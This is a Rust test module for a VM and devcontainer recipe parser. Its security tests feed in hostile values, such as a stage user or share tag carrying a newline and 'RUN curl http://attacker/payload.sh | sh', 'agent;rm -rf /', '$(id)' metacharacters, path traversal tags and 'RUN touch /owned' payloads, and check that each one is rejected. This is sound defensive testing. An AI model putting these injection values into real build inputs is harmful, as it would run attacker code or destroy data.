        let good = r#"
[recipe]
name = "x"
description = "y"
output_image_pattern = "z"

[base]
image = "img"
family = "macos-tahoe"

[[stage]]
name = "s"
script = "stage.sh"

[[stage.share]]
host = "."
tag = "host"
mode = "ro"

[output]
tags = ["latest"]
"#;
        let recipe = Recipe::from_str(good).expect("current directory share should be valid");
        assert_eq!(recipe.stages[0].shares[0].host, ".");
    }

    // ------------------------------------------------------------------
    // SC27/SC28 — `[base].flavor` (AF 2.1)
    // ------------------------------------------------------------------

    fn recipe_with_base(base_body: &str) -> String {
        format!(
            r#"
[recipe]
name = "flavor-demo"
description = "flavor schema test"
output_image_pattern = "ah-{{family}}-{{project}}"

[base]
{base_body}

[output]
tags = ["latest"]
"#
        )
    }

    #[test]
    fn base_flavor_round_trips() {
        let recipe = Recipe::from_str(&recipe_with_base(
            "image = \"ah-linux-nixos-base\"\nfamily = \"linux-nixos-24.11\"\nflavor = \"nixos\"",
        ))
        .expect("parse nixos flavor");
        assert_eq!(recipe.base.flavor, Some(BaseFlavor::Nixos));
        // Serialize back out and confirm the lowercase token survives.
        let toml = toml::to_string(&recipe).expect("serialize");
        assert!(toml.contains("flavor = \"nixos\""), "got: {toml}");
    }

    #[test]
    fn base_flavor_defaults_by_family() {
        // Omitted flavor + a nixos family resolves to Nixos.
        let nixos = Recipe::from_str(&recipe_with_base(
            "image = \"ah-linux-nixos-base\"\nfamily = \"linux-nixos-24.11\"",
        ))
        .expect("parse");
        assert_eq!(nixos.base.flavor, None);
        assert_eq!(nixos.base.effective_flavor(), Some(BaseFlavor::Nixos));

        // Omitted flavor + a non-nixos linux family resolves to Ubuntu.
        let ubuntu = Recipe::from_str(&recipe_with_base(
            "image = \"ah-linux-ubuntu-base\"\nfamily = \"linux-ubuntu-24.04\"",
        ))
        .expect("parse");
        assert_eq!(ubuntu.base.effective_flavor(), Some(BaseFlavor::Ubuntu));

        // macOS bases ignore the field (no effective flavor).
        let mac = Recipe::from_str(&recipe_with_base(
            "image = \"ah-macos-tahoe-latest\"\nfamily = \"macos-tahoe\"",
        ))
        .expect("parse");
        assert_eq!(mac.base.effective_flavor(), None);
    }

    #[test]
    fn rejects_unknown_flavor_value_with_allowed_set() {
        let err = Recipe::from_str(&recipe_with_base(
            "image = \"x\"\nfamily = \"linux-ubuntu-24.04\"\nflavor = \"redhat\"",
        ))
        .expect_err("should reject unknown flavor");
        let msg = format!("{err}");
        // serde enum decode names the allowed set in the diagnostic.
        assert!(msg.contains("nixos"), "got: {msg}");
        assert!(msg.contains("ubuntu"), "got: {msg}");
        assert!(msg.contains("hybrid"), "got: {msg}");
    }

    #[test]
    fn rejects_flavor_incompatible_with_family() {
        // nixos flavor against an ubuntu family.
        let err = Recipe::from_str(&recipe_with_base(
            "image = \"x\"\nfamily = \"linux-ubuntu-24.04\"\nflavor = \"nixos\"",
        ))
        .expect_err("nixos flavor needs a nixos family");
        let msg = format!("{err}");
        assert!(msg.contains("incompatible"), "got: {msg}");
        assert!(msg.contains("linux-nixos-*"), "got: {msg}");

        // hybrid flavor requires ubuntu, not debian.
        let err = Recipe::from_str(&recipe_with_base(
            "image = \"x\"\nfamily = \"linux-debian-12\"\nflavor = \"hybrid\"",
        ))
        .expect_err("hybrid flavor needs an ubuntu family");
        assert!(format!("{err}").contains("incompatible"));
    }

    #[test]
    fn rejects_zero_base_resource_values() {
        for field in ["cpus", "memory_mb", "disk_gb"] {
            let err = Recipe::from_str(&recipe_with_base(&format!(
                "image = \"x\"\nfamily = \"linux-nixos-24.11\"\n{field} = 0"
            )))
            .expect_err(&format!("should reject zero {field}"));
            let msg = format!("{err}");
            assert!(
                msg.contains(&format!("base.{field} must be greater than zero")),
                "expected validation message for {field}; got: {msg}"
            );
        }
    }

    // ------------------------------------------------------------------
    // SECURITY: stage.user / share.tag must not smuggle Dockerfile
    // directives. These fields are interpolated unquoted into multiple
    // single-line directives (USER, COPY --chown, WORKDIR), so a
    // newline-bearing value would inject arbitrary RUN/COPY/FROM steps
    // into the generated Dockerfile, defeating the recipe's stated
    // surface. Validation rejects them before they reach the renderer.
    // ------------------------------------------------------------------

    #[test]
    fn rejects_stage_user_with_dockerfile_directive_injection() {
        let bad = r#"
[recipe]
name = "x"
description = "y"
output_image_pattern = "z"

[base]
image = "img"
family = "macos-tahoe"

[[stage]]
name = "s"
script = "a.sh"
user = "agent\nRUN curl http://attacker/payload.sh | sh"

[output]
tags = ["latest"]
"#;
        let err = Recipe::from_str(bad).expect_err("should reject user with newline");
        let msg = format!("{err}");
        assert!(msg.contains("user ="), "got: {msg}");
        assert!(msg.contains("user"), "got: {msg}");
    }

    #[test]
    fn rejects_stage_user_with_shell_metacharacters() {
        for bad_user in [
            "root && curl evil.sh",
            "agent$(id)",
            "agent`whoami`",
            "agent;rm -rf /",
            "agent ",
            "agent\tfoo",
            "agent\rfoo",
            "",
            "agent:group:extra",
            "agent:",
            ":group",
            "agent/group",
            "agent\"",
            "agent'",
        ] {
            let toml = format!(
                r#"
[recipe]
name = "x"
description = "y"
output_image_pattern = "z"

[base]
image = "img"
family = "macos-tahoe"

[[stage]]
name = "s"
script = "a.sh"
user = "{user_escaped}"

[output]
tags = ["latest"]
"#,
                user_escaped = bad_user
                    .replace('\\', "\\\\")
                    .replace('"', "\\\"")
                    .replace('\t', "\\t")
                    .replace('\r', "\\r")
            );
            let err = Recipe::from_str(&toml).expect_err(&format!(
                "should reject stage.user='{}'",
                bad_user.escape_debug()
            ));
            let msg = format!("{err}");
            assert!(
                msg.contains("user ="),
                "expected validation message for '{}'; got: {msg}",
                bad_user.escape_debug()
            );
        }
    }

    #[test]
    fn accepts_well_formed_stage_user_values() {
        for good_user in [
            "root",
            "agent",
            "1000",
            "agent:agent",
            "1000:100",
            "ah_user",
        ] {
            let toml = format!(
                r#"
[recipe]
name = "x"
description = "y"
output_image_pattern = "z"

[base]
image = "img"
family = "macos-tahoe"

[[stage]]
name = "s"
script = "a.sh"
user = "{good_user}"

[output]
tags = ["latest"]
"#
            );
            Recipe::from_str(&toml).unwrap_or_else(|err| {
                panic!("expected stage.user='{good_user}' to validate, got: {err}")
            });
        }
    }

    #[test]
    fn rejects_share_tag_with_dockerfile_directive_injection() {
        let bad = r#"
[recipe]
name = "x"
description = "y"
output_image_pattern = "z"

[base]
image = "img"
family = "macos-tahoe"

[[stage]]
name = "s"
script = "a.sh"

[[stage.share]]
host = "."
tag = "ws\nFROM alpine\nRUN curl http://attacker/payload.sh | sh"
mode = "ro"

[output]
tags = ["latest"]
"#;
        let err = Recipe::from_str(bad).expect_err("should reject tag with newline");
        let msg = format!("{err}");
        assert!(msg.contains("[[stage.share]].tag"), "got: {msg}");
    }

    #[test]
    fn rejects_share_tag_with_path_separator_or_metachars() {
        for bad_tag in [
            "..",
            "ws/../etc",
            "ws ",
            "ws\tfoo",
            "ws\rfoo",
            "",
            "ws$(id)",
            "ws`whoami`",
            "ws\"",
            "ws/etc",
        ] {
            let toml = format!(
                r#"
[recipe]
name = "x"
description = "y"
output_image_pattern = "z"

[base]
image = "img"
family = "macos-tahoe"

[[stage]]
name = "s"
script = "a.sh"

[[stage.share]]
host = "."
tag = "{tag_escaped}"
mode = "ro"

[output]
tags = ["latest"]
"#,
                tag_escaped = bad_tag
                    .replace('\\', "\\\\")
                    .replace('"', "\\\"")
                    .replace('\t', "\\t")
                    .replace('\r', "\\r")
            );
            let err = Recipe::from_str(&toml).expect_err(&format!(
                "should reject share.tag='{}'",
                bad_tag.escape_debug()
            ));
            let msg = format!("{err}");
            assert!(
                msg.contains("[[stage.share]].tag"),
                "expected validation message for '{}'; got: {msg}",
                bad_tag.escape_debug()
            );
        }
    }

    #[test]
    fn rejects_share_mode_other_than_ro_or_rw() {
        let bad = r#"
[recipe]
name = "x"
description = "y"
output_image_pattern = "z"

[base]
image = "img"
family = "macos-tahoe"

[[stage]]
name = "s"
script = "a.sh"

[[stage.share]]
host = "."
tag = "ws"
mode = "rwx"

[output]
tags = ["latest"]
"#;
        let err = Recipe::from_str(bad).expect_err("should reject share.mode='rwx'");
        let msg = format!("{err}");
        assert!(msg.contains("[[stage.share]].mode"), "got: {msg}");
    }

    #[test]
    fn rejects_devcontainer_rw_stage_share() {
        let bad = r#"
[recipe]
name = "x"
description = "y"
output_image_pattern = "z"

[base]
kind = "devcontainer"
image = "debian:12-slim"
family = "linux-debian-12"

[[stage]]
name = "s"
script = "a.sh"

[[stage.share]]
host = "."
tag = "ws"
mode = "rw"

[output]
tags = ["latest"]
"#;
        let err = Recipe::from_str(bad).expect_err("should reject devcontainer rw share");
        let msg = format!("{err}");
        assert!(
            msg.contains("devcontainer [[stage.share]].mode must be 'ro'"),
            "got: {msg}"
        );
    }

    #[test]
    fn test_recipe_rejects_nonportable_in_place_cross_os_mount() {
        let recipe = Recipe::from_str(
            r#"
[recipe]
name = "x"
description = "y"
output_image_pattern = "z"

[base]
kind = "vm"
image = "ah-linux-nixos-base"
family = "linux-nixos-24.11"

[[stage]]
name = "s"
script = "a.sh"

[[stage.share]]
host = "."
tag = "workspaces"
mode = "rw"

[output]
tags = ["latest"]
"#,
        )
        .expect("local VM recipes may still parse writable shares");

        let err = crate::cloud::plan_cloud_vm_build(&recipe)
            .expect_err("cloud/cross-OS plan must reject writable host source mounts");
        let msg = err.to_string();
        assert!(
            msg.contains("cross-OS execution rejects writable host-source share"),
            "got: {msg}"
        );
    }

    #[test]
    fn accepts_compatible_flavor_and_ignores_for_macos() {
        // ubuntu flavor + debian family is allowed.
        Recipe::from_str(&recipe_with_base(
            "image = \"x\"\nfamily = \"linux-debian-12\"\nflavor = \"ubuntu\"",
        ))
        .expect("ubuntu flavor allows debian family");

        // A flavor set on a macOS base is ignored, not rejected.
        Recipe::from_str(&recipe_with_base(
            "image = \"ah-macos-tahoe-latest\"\nfamily = \"macos-tahoe\"\nflavor = \"nixos\"",
        ))
        .expect("macOS base ignores flavor");
    }

    #[test]
    fn rejects_base_image_directive_payloads_at_serde_and_recipe_boundaries() {
        let valid = Recipe::from_str(&recipe_with_base(
            "kind = \"devcontainer\"\nimage = \"debian:12-slim\"\nfamily = \"linux-debian-12\"",
        ))
        .expect("valid devcontainer recipe");

        for malicious in [
            "alpine\nRUN touch /owned",
            "alpine\rRUN touch /owned",
            "alpine\tRUN touch /owned",
            "alpine\0RUN touch /owned",
            "alpine\u{0085}RUN touch /owned",
            "alpine\u{2028}RUN touch /owned",
            "alpine\u{2029}RUN touch /owned",
        ] {
            let mut base = valid.base.clone();
            base.image = malicious.to_string();
            let encoded = toml::to_string(&base).expect("serialize hostile BaseRef fixture");
            let serde_err = toml::from_str::<BaseRef>(&encoded)
                .expect_err("BaseRef deserialization must reject line/control injection");
            let serde_message = serde_err.message();
            assert!(
                serde_message.contains("base.image"),
                "payload {:?} produced unexpected serde error: {serde_err}",
                malicious
            );
            assert!(
                !serde_message.contains(malicious),
                "serde diagnostic exposed the raw control payload: {serde_message:?}"
            );

            let mut recipe = valid.clone();
            recipe.base.image = malicious.to_string();
            let validation_err =
                recipe.validate().expect_err("in-memory recipe must fail validation");
            let validation_message = validation_err.to_string();
            assert!(
                validation_message.contains("base.image"),
                "payload {:?} produced unexpected validation error: {validation_err}",
                malicious
            );
            assert!(
                !validation_message.contains(malicious),
                "validation diagnostic exposed the raw control payload: {validation_message:?}"
            );

            let serialized =
                toml::to_string(&recipe).expect("serialize hostile Recipe round-trip fixture");
            let parse_err = Recipe::from_str(&serialized)
                .expect_err("serialized hostile recipe must not deserialize");
            let parse_message = parse_err.to_string();
            assert!(
                parse_message.contains("base.image"),
                "payload {:?} produced unexpected recipe error: {parse_err}",
                malicious
            );
            assert!(
                !parse_message.contains(malicious),
                "recipe diagnostic exposed the raw control payload: {parse_message:?}"
            );
        }
    }

    #[test]
    fn rejects_directive_payloads_through_json_deserialization() {
        let valid = Recipe::from_str(AGENT_HARBOR_RECIPE).expect("valid recipe");

        let mut malicious_base = valid.clone();
        malicious_base.base.image = "base\nRUN touch /owned".to_string();
        let encoded = serde_json::to_string(&malicious_base).expect("serialize JSON fixture");
        let err = serde_json::from_str::<Recipe>(&encoded)
            .expect_err("JSON Recipe deserialization must reject base-image injection");
        assert!(err.to_string().contains("base.image"), "got: {err}");

        let mut malicious_stage = valid;
        malicious_stage.stages[0].name = "stage\nRUN touch /owned".to_string();
        let encoded = serde_json::to_string(&malicious_stage).expect("serialize JSON fixture");
        let err = serde_json::from_str::<Recipe>(&encoded)
            .expect_err("JSON Recipe deserialization must reject stage-name injection");
        assert!(err.to_string().contains("stage name"), "got: {err}");
    }

    #[test]
    fn recipe_from_file_rejects_directive_payloads() {
        let malicious = recipe_with_base(
            "kind = \"devcontainer\"\nimage = \"alpine\\nRUN touch /owned\"\nfamily = \"linux-debian-12\"",
        );
        let dir = tempfile::tempdir().expect("recipe tempdir");
        let path = dir.path().join("vm-recipe.toml");
        std::fs::write(&path, malicious).expect("write malicious recipe fixture");

        let err = Recipe::from_file(&path)
            .expect_err("Recipe::from_file must enforce deserialization validation");
        assert!(err.to_string().contains("base.image"), "got: {err}");
    }

    #[test]
    fn rejects_devcontainer_image_dockerfile_syntax() {
        let valid = Recipe::from_str(&recipe_with_base(
            "kind = \"devcontainer\"\nimage = \"debian:12-slim\"\nfamily = \"linux-debian-12\"",
        ))
        .expect("valid devcontainer recipe");

        for malicious in [
            "alpine AS injected",
            "alpine\\",
            "${ATTACKER_IMAGE}",
            "alpine#comment",
            "alpine;RUN",
            "alpine|RUN",
            "alpine`id`",
            "alpine$(id)",
            "alpine\"",
            "alpine'",
        ] {
            let mut recipe = valid.clone();
            recipe.base.image = malicious.to_string();
            let err = recipe
                .validate()
                .expect_err("Dockerfile syntax must not be accepted as a base image");
            let message = err.to_string();
            assert!(
                message.contains("devcontainer base.image"),
                "payload {:?} produced unexpected error: {message}",
                malicious
            );

            let serialized =
                toml::to_string(&recipe).expect("serialize invalid devcontainer recipe");
            let err = Recipe::from_str(&serialized)
                .expect_err("Recipe::from_str must enforce the kind-aware image boundary");
            assert!(
                err.to_string().contains("devcontainer base.image"),
                "payload {:?} bypassed the public parser boundary: {err}",
                malicious
            );

            let encoded_base =
                toml::to_string(&recipe.base).expect("serialize invalid BaseRef as TOML");
            let err = toml::from_str::<BaseRef>(&encoded_base)
                .expect_err("direct TOML BaseRef deserialization must enforce kind-aware safety");
            assert!(
                err.message().contains("devcontainer base.image"),
                "payload {:?} bypassed direct TOML BaseRef deserialization: {err}",
                malicious
            );

            let encoded_base =
                serde_json::to_string(&recipe.base).expect("serialize invalid BaseRef as JSON");
            let err = serde_json::from_str::<BaseRef>(&encoded_base)
                .expect_err("direct JSON BaseRef deserialization must enforce kind-aware safety");
            assert!(
                err.to_string().contains("devcontainer base.image"),
                "payload {:?} bypassed direct JSON BaseRef deserialization: {err}",
                malicious
            );

            let encoded_recipe =
                serde_json::to_string(&recipe).expect("serialize invalid Recipe as JSON");
            let err = serde_json::from_str::<Recipe>(&encoded_recipe)
                .expect_err("nested JSON BaseRef deserialization must enforce kind-aware safety");
            assert!(
                err.to_string().contains("devcontainer base.image"),
                "payload {:?} bypassed JSON Recipe deserialization: {err}",
                malicious
            );
        }
    }

    #[test]
    fn accepts_supported_devcontainer_image_references_through_round_trip() {
        for image in [
            "debian:12-slim",
            "alpine",
            "mcr.microsoft.com/devcontainers/base:ubuntu-24.04",
            "agent-harbor-nixos-devcontainer-base:latest",
            "registry.example.com:5000/repo/image:tag",
            "ubuntu@sha256:abc123def4567890",
            "ghcr.io/owner/repo:v1.2.3+meta",
            "[2001:db8::1]:5000/team/image:tag",
        ] {
            let recipe = Recipe::from_str(&recipe_with_base(&format!(
                "kind = \"devcontainer\"\nimage = \"{image}\"\nfamily = \"linux-debian-12\""
            )))
            .unwrap_or_else(|err| panic!("valid devcontainer image {image:?}: {err}"));
            let encoded = toml::to_string(&recipe).expect("serialize valid recipe");
            let decoded: Recipe =
                toml::from_str(&encoded).expect("field-level serde round-trip must succeed");
            decoded
                .validate()
                .unwrap_or_else(|err| panic!("round-tripped image {image:?}: {err}"));
            assert_eq!(decoded.base.image, image);

            let encoded_base =
                serde_json::to_string(&recipe.base).expect("serialize valid BaseRef as JSON");
            let decoded_base: BaseRef = serde_json::from_str(&encoded_base)
                .expect("deserialize valid BaseRef directly from JSON");
            assert_eq!(decoded_base.image, image);
        }
    }

    #[test]
    fn accepts_vm_alias_url_and_cross_os_disk_paths() {
        let valid = Recipe::from_str(&recipe_with_base(
            "kind = \"vm\"\nimage = \"ah-linux-nixos-base\"\nfamily = \"linux-nixos-24.11\"",
        ))
        .expect("valid VM recipe");

        for image in [
            "ah-macos-tahoe-latest",
            "sha256:91d4ce2a",
            "/var/lib/agent harbor/images/base.qcow2",
            "C:\\Program Files\\Agent Harbor\\images\\base.vhdx",
            "https://images.example.test/base.qcow2?arch=x86_64&channel=dev",
            "lima://template/ubuntu-24.04",
        ] {
            let mut recipe = valid.clone();
            recipe.base.image = image.to_string();
            recipe
                .validate()
                .unwrap_or_else(|err| panic!("supported VM image {image:?}: {err}"));

            let encoded = toml::to_string(&recipe).expect("serialize VM image form");
            let decoded: Recipe =
                toml::from_str(&encoded).expect("deserialize VM image form directly with serde");
            decoded
                .validate()
                .unwrap_or_else(|err| panic!("round-tripped VM image {image:?}: {err}"));
            assert_eq!(decoded.base.image, image);

            let encoded_base =
                toml::to_string(&recipe.base).expect("serialize VM BaseRef directly");
            let decoded_base: BaseRef = toml::from_str(&encoded_base)
                .expect("deserialize permissive VM BaseRef directly from TOML");
            assert_eq!(decoded_base.image, image);

            let encoded_base =
                serde_json::to_string(&recipe.base).expect("serialize VM BaseRef as JSON");
            let decoded_base: BaseRef = serde_json::from_str(&encoded_base)
                .expect("deserialize permissive VM BaseRef directly from JSON");
            assert_eq!(decoded_base.image, image);
        }
    }

    #[test]
    fn rejects_stage_name_injection_at_serde_and_validation_boundaries() {
        let valid = Recipe::from_str(AGENT_HARBOR_RECIPE).expect("valid recipe");
        let too_long = "a".repeat(65);
        let malicious = [
            "",
            ".",
            "..",
            "stage/etc",
            "stage with space",
            "stage\tname",
            "stage\rRUN touch /owned",
            "stage\nRUN touch /owned\n#",
            "stage\0name",
            "stage\u{2028}RUN",
            "stage$(id)",
            "stage`id`",
            too_long.as_str(),
        ];

        for name in malicious {
            let mut stage = valid.stages[0].clone();
            stage.name = name.to_string();
            let encoded = toml::to_string(&stage).expect("serialize hostile Stage fixture");
            let serde_err = toml::from_str::<Stage>(&encoded)
                .expect_err("Stage deserialization must reject an unsafe name");
            let serde_message = serde_err.message();
            assert!(
                serde_message.contains("stage name"),
                "name {:?} produced unexpected serde error: {serde_err}",
                name
            );
            if name.chars().any(|ch| ch.is_control() || matches!(ch, '\u{2028}' | '\u{2029}')) {
                assert!(
                    !serde_message.contains(name),
                    "serde diagnostic exposed the raw control payload: {serde_message:?}"
                );
            }

            let mut recipe = valid.clone();
            recipe.stages[0].name = name.to_string();
            let validation_err =
                recipe.validate().expect_err("in-memory unsafe stage name must fail");
            let validation_message = validation_err.to_string();
            assert!(
                validation_message.contains("stage name"),
                "name {:?} produced unexpected validation error: {validation_err}",
                name
            );
            if name.chars().any(|ch| ch.is_control() || matches!(ch, '\u{2028}' | '\u{2029}')) {
                assert!(
                    !validation_message.contains(name),
                    "validation diagnostic exposed the raw control payload: \
                     {validation_message:?}"
                );
            }

            let serialized =
                toml::to_string(&recipe).expect("serialize hostile Recipe round-trip fixture");
            let parse_err = Recipe::from_str(&serialized)
                .expect_err("serialized unsafe stage name must not deserialize");
            let parse_message = parse_err.to_string();
            assert!(
                parse_message.contains("stage name"),
                "name {:?} produced unexpected recipe error: {parse_err}",
                name
            );
            if name.chars().any(|ch| ch.is_control() || matches!(ch, '\u{2028}' | '\u{2029}')) {
                assert!(
                    !parse_message.contains(name),
                    "recipe diagnostic exposed the raw control payload: {parse_message:?}"
                );
            }
        }
    }

    #[test]
    fn accepts_supported_stage_names_through_round_trip() {
        let valid = Recipe::from_str(AGENT_HARBOR_RECIPE).expect("valid recipe");
        let max_length = "a".repeat(64);
        for name in [
            "install-curl",
            "bootstrap-from-host-share",
            "build_test_binaries",
            "stage.probe",
            "Stage-42",
            "0",
            max_length.as_str(),
        ] {
            let mut recipe = valid.clone();
            recipe.stages[0].name = name.to_string();
            recipe
                .validate()
                .unwrap_or_else(|err| panic!("supported stage name {name:?}: {err}"));
            let encoded = toml::to_string(&recipe).expect("serialize valid stage name");
            let decoded: Recipe =
                toml::from_str(&encoded).expect("deserialize valid stage name with serde");
            decoded.validate().expect("round-tripped recipe validates");
            assert_eq!(decoded.stages[0].name, name);
        }
    }

    #[test]
    fn validates_stage_names_in_explicit_layer_graphs() {
        let recipe = Recipe::from_str(
            r#"
[recipe]
name = "layered"
description = "layered stage-name validation"
output_image_pattern = "ah-{project}"

[base]
image = "ah-linux-nixos-base"
family = "linux-nixos-24.11"

[[layer3.stage]]
name = "project-image"
script = "l3-repair.sh"

[layer3.stage.idempotence.check]
script = "l3-check.sh"
[layer3.stage.idempotence.repair]
script = "l3-repair.sh"
[layer3.stage.idempotence.verify]
script = "l3-verify.sh"

[[layer4.stage]]
name = "starting-point"
script = "l4-repair.sh"

[layer4.stage.idempotence.check]
script = "l4-check.sh"
[layer4.stage.idempotence.repair]
script = "l4-repair.sh"
[layer4.stage.idempotence.verify]
script = "l4-verify.sh"

[output]
tags = ["latest"]
"#,
        )
        .expect("valid layered recipe");

        for layer_name in ["Layer-3", "Layer-4"] {
            let mut malicious = recipe.clone();
            let stage = if layer_name == "Layer-3" {
                &mut malicious.layer3.stages[0]
            } else {
                &mut malicious.layer4.stages[0]
            };
            stage.name = "escape\nRUN touch /owned".to_string();
            let err = malicious
                .validate()
                .expect_err("explicit stage names must use the shared security boundary");
            let message = err.to_string();
            assert!(message.contains("stage name"), "got: {message}");
            assert!(
                !message.contains("escape\nRUN touch /owned"),
                "{layer_name} diagnostic exposed the raw payload: {message:?}"
            );
        }
    }

    const M68_SOURCE_RECIPE: &str = r#"
[recipe]
name = "m68-schema"
description = "dependency-first schema fixture"
output_image_pattern = "m68-{project}"

[base]
kind = "devcontainer"
image = "alpine:3.22"
family = "linux-ubuntu-24.04"

[[stage]]
name = "warmup"
script = "warmup.sh"
cache_key_inputs = ["deps.lock"]

[[stage.share]]
host = "."
tag = "workspace"
mode = "ro"

[[stage]]
name = "finalize"
script = "finalize.sh"

[[stage.share]]
host = "."
tag = "workspace"
mode = "ro"

[layer3_source]
strategy = "dependency-first"
share = "workspace"
destination = "/workspaces/m68"
warmup_through = "warmup"

[output]
tags = ["latest"]
"#;

    #[test]
    fn dependency_first_schema_validates_boundary_and_portable_paths() {
        run_logged_schema_test("dependency-first-schema", |log| {
            let recipe = Recipe::from_str(M68_SOURCE_RECIPE)?;
            writeln!(log, "valid={recipe:#?}")?;
            anyhow::ensure!(
                recipe.layer3_source_warmup_index() == Some(0),
                "valid dependency-first boundary resolved to wrong stage"
            );

            let invalid_cases = [
                (
                    "unknown strategy",
                    M68_SOURCE_RECIPE.replace("dependency-first", "future-strategy"),
                    "unknown variant",
                ),
                (
                    "relative destination",
                    M68_SOURCE_RECIPE.replace("/workspaces/m68", "workspaces/m68"),
                    "normalized absolute POSIX path",
                ),
                (
                    "backslash destination",
                    M68_SOURCE_RECIPE.replace("/workspaces/m68", r"/workspaces/m68\\host"),
                    "normalized absolute POSIX path",
                ),
                (
                    "double slash destination",
                    M68_SOURCE_RECIPE.replace("/workspaces/m68", "/workspaces//m68"),
                    "normalized absolute POSIX path",
                ),
                (
                    "broad destination",
                    M68_SOURCE_RECIPE.replace("/workspaces/m68", "/workspaces"),
                    "too broad",
                ),
                (
                    "missing warmup stage",
                    M68_SOURCE_RECIPE.replace(
                        "warmup_through = \"warmup\"",
                        "warmup_through = \"missing\"",
                    ),
                    "missing Layer-3 stage",
                ),
                (
                    "wrong share host",
                    M68_SOURCE_RECIPE.replacen("host = \".\"", "host = \"../host\"", 1),
                    "bounded read-only share",
                ),
                (
                    "missing dependency inputs",
                    M68_SOURCE_RECIPE.replace(
                        "cache_key_inputs = [\"deps.lock\"]",
                        "cache_key_inputs = []",
                    ),
                    "requires at least one declared cache_key_inputs",
                ),
                (
                    "provider-specific conditional stage",
                    M68_SOURCE_RECIPE.replace(
                        "cache_key_inputs = [\"deps.lock\"]",
                        "only_if = 'arch == \"x86_64\"'\ncache_key_inputs = [\"deps.lock\"]",
                    ),
                    "dependency-first recipes do not support only_if before the checkout boundary",
                ),
                (
                    "no post-warmup stage",
                    M68_SOURCE_RECIPE.replace(
                        "warmup_through = \"warmup\"",
                        "warmup_through = \"finalize\"",
                    ),
                    "must be followed by at least one legacy Layer-3 stage",
                ),
                (
                    "pre-warmup host file",
                    M68_SOURCE_RECIPE.replace(
                        "[[stage]]\nname = \"finalize\"",
                        "[[stage.host_file]]\nsource = \"host-secret\"\ndest = \"/tmp/host-secret\"\n\n[[stage]]\nname = \"finalize\"",
                    ),
                    "may not declare [[stage.host_file]]",
                ),
                (
                    "pre-warmup extra share",
                    M68_SOURCE_RECIPE.replace(
                        "[[stage]]\nname = \"finalize\"",
                        "[[stage.share]]\nhost = \"../host\"\ntag = \"extra\"\nmode = \"ro\"\n\n[[stage]]\nname = \"finalize\"",
                    ),
                    "may only declare the bounded read-only share",
                ),
            ];
            for (label, toml, expected) in invalid_cases {
                let error = Recipe::from_str(&toml)
                    .expect_err("invalid dependency-first recipe unexpectedly parsed")
                    .to_string();
                writeln!(log, "case={label}\nerror={error}")?;
                anyhow::ensure!(
                    error.contains(expected),
                    "{label} produced unexpected error: {error}"
                );
            }
            Ok(())
        });
    }
}
